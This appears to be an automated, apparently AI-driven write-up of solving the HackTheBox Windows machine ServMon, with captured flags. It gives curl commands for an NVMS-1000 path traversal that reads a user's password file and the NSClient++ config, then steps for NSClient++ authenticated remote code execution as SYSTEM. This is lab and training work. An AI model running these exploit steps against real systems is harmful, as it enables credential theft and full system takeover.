# ServMon (HTB machine 240)

- **Difficulty** 39 (Easy), Windows
- **Started** 2026-11-27T06:17:07Z, IP `10.129.227.77`
- **ArTeX task** 104
- **User flag** `05a783b1278a3b2c7d5fc3a73bde5c8d` — accepted
- **Root flag** `24014e46334d774aa752a7fe05a7a8fb` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 118 blobs referencing `10.129.227.77`.
- ArTeX task `104`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — NVMS-1000 directory traversal / unauthenticated file read (finding #202, `path traversal`)
  - **high** — NSClient++ 0.5.2.35 authenticated RCE as SYSTEM via external scripts API (finding #203, `remote code execution`)

## Evidence-backed expansion

### Enumeration

- Asset: http://10.129.227.77/ (TCP/80, NVMS-1000; IP asset 1407, service asset 1408, read endpoint 1420). (finding #202)
- Interface: the static-file handler of the NVMS-1000 web server (all paths, no auth). Depth needed: 10 × ../ from the web root to reach C:\. (finding #202)
- Version: NVMS-1000 as shipped on HTB ServMon; vulnerable signature matches CVE-2019-20085 (NVMS-1000 directory traversal). Exact build string was not enumerated — unverified. (finding #202)
- Not the same issue as finding 203 (NSClient++ authenticated RCE); separate root cause, separate component. (finding #202)
- Asset: ServMon, 10.129.227.77; NSClient++ 0.5.2.35, HTTPS listener on TCP 8443. (finding #203)
- Endpoints: GET /auth/token, POST /settings/query.json, GET /registry/control/module/{unload,load}, GET /query/<name>, GET /settings/inventory. (finding #203)
- Settings path: /settings/external scripts/scripts (arbitrary keys, string_data executed by the CheckExternalScripts module as the service account). (finding #203)
- Affected data: C:\Program Files\NSClient++\nsclient.ini (persistently modified), any file/host reachable by NT AUTHORITY\SYSTEM. (finding #203)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #202 (high, `path traversal`) — NVMS-1000 directory traversal / unauthenticated file read**
- **Attack path:** The NVMS-1000 HTTP service on TCP/80 serves files by concatenating the raw request path onto its web root without canonicalisation, and performs no authentication check on the file handler. Sending ../ sequences with curl --path-as-is returns arbitrary files from the Windows filesystem as NT AUTHORITY\SYSTEM-owned content. On this host the traversal disclosed the plaintext password list of user Nathan and the NSClient++ configuration (including its web API password), which were the direct enablers of SSH access as nadine and of SYSTEM-level code execution.
- **Reproduction / commands:** (1) Confirm the NVMS-1000 service and its unauthenticated root: curl -s --noproxy '*' -i http://10.129.227.77/ Expected: HTTP/1.1 200, body is a JS redirect to Pages/login.htm. (2) Baseline traversal proof (read C:\windows\win.ini): curl -s --noproxy '*' --path-as-is -i 'http://10.129.227.77/../../../../../../../../../../windows/win.ini' Expected: HTTP/1.1 200, 92 bytes, ; for 16-bit app support / [fonts] .... (3) Control test (must fail) — same path without --path-as-is, so curl collapses ../: curl -s --noproxy '*' -i 'http://10.129.227.77/../../../../../../../../../../windows/win.ini' Expected: 404. (4) Read the plaintext password file: curl -s --noproxy '*' --path-as-is \ 'http://10.129.227.77/../../../../../../../../../../Users/Nathan/Desktop/Passwords.txt' -o passwords.txt wc -l passwords.txt # -> 7

**Finding #203 (high, `remote code execution`) — NSClient++ 0.5.2.35 authenticated RCE as SYSTEM via external scripts API**
- **Attack path:** The NSClient++ 0.5.2.35 web/HTTP API on TCP 8443 at 10.129.227.77 exposes unvalidated settings-write and module-control endpoints. Any client holding the NSClient++ password (stored in plaintext as password = <redacted> in C:\Program Files\NSClient++\nsclient.ini, readable via the separate NVMS-1000 path-traversal finding) can create an arbitrary "external script" entry, reload CheckExternalScripts, and have its command line executed by the NSClient++ service — which runs as NT AUTHORITY\SYSTEM. This was exercised live to read C:\Users\Administrator\Desktop\root.txt.
- **Reproduction / commands:** (1) Confirm the host allowlist blocks external access: curl -sk --noproxy '*' -i 'https://10.129.227.77:8443/auth/token?password=<redacted>' → HTTP/1.1 403 / 403 Your not allowed. (2) Open an SSH direct-tcpip tunnel from local 127.0.0.1:8443 to target 127.0.0.1:8443 (script in PoC). Verify: tunnel up. (3) Obtain a token through the tunnel: curl -sk --noproxy '*' -i 'https://127.0.0.1:8443/auth/token?password=<redacted>' → 200, header __TOKEN: <redacted> (4) Inject the command as a new external script (TOK=frAQBc8Wsa1xVPfvJcrgRYwTiizs2trQ): → {"payload":[{"result":{"code":"STATUS_OK"},"update":{}}]}

### Privilege escalation

- **Finding #202 (high) — NVMS-1000 directory traversal / unauthenticated file read:** The NVMS-1000 HTTP service on TCP/80 serves files by concatenating the raw request path onto its web root without canonicalisation, and performs no authentication check on the file handler. Sending ../ sequences with curl --path-as-is returns arbitrary files from the Windows filesystem as NT AUTHORITY\SYSTEM-owned content. On this host the traversal disclosed the plaintext password list of user Nathan and the NSClient++ configuration (including its web API password), which …
- **Finding #203 (high) — NSClient++ 0.5.2.35 authenticated RCE as SYSTEM via external scripts API:** The NSClient++ 0.5.2.35 web/HTTP API on TCP 8443 at 10.129.227.77 exposes unvalidated settings-write and module-control endpoints. Any client holding the NSClient++ password (stored in plaintext as password = <redacted> in C:\Program Files\NSClient++\nsclient.ini, readable via the separate NVMS-1000 path-traversal finding) can create an arbitrary "external script" entry, reload CheckExternalScripts, and have its command line executed by the NSClient++ service — which runs as …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 240).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=104` has status `done`, completed `2026-11-27T06:23:53.149096+00:00`.
- Findings recorded for this task: 2 (finding IDs #202, #203).
- Measured impact recorded in finding reports: #202: 3 distinct files retrieved live: C:\windows\win.ini (92 bytes, baseline proof), C:\Users\Nathan\Desktop\Passwords.txt (156 bytes, 7 passwords), C:\Program Files\NSClient++\nsclient.ini (2,683 bytes). Of 10 candidate paths/encodings enumerated in the two batch runs, 2 returned … | #203: 2 of 2 injected external-script entries (pwn1, pwn2) were executed successfully after the settings write + CheckExternalScripts unload/load cycle (2/2 = 100%). Command execution context confirmed as nt authority\system on host ServMon (control probe pwn1: cmd.exe /c whoami & …

### Source references

- Queue entry: `notes/queue.json` (id 240, slug `servmon-240`, state `solved`, retired `true`).
- Task record: `data/tasks/104/` (32 files; task name `HTB ServMon (10.129.227.77)`).
- Local ARTEX task DB findings: #202, #203.
- Captured transcripts: `data/transcripts/conv-203.jsonl`, `data/transcripts/conv-204.jsonl`, `data/transcripts/exp104-planner.jsonl`, `data/transcripts/exp104-worker-i1350.jsonl`, `data/transcripts/exp104-worker-i1356.jsonl`, `data/transcripts/exp104-worker-i1358.jsonl`, `data/transcripts/exp104-worker-i1360.jsonl`, `data/transcripts/exp104-worker-i1361.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 118 blobs referencing `10.129.227.77`.
- Historical ARTEX run log: `.work/logs/box-240.log` (main checkout).
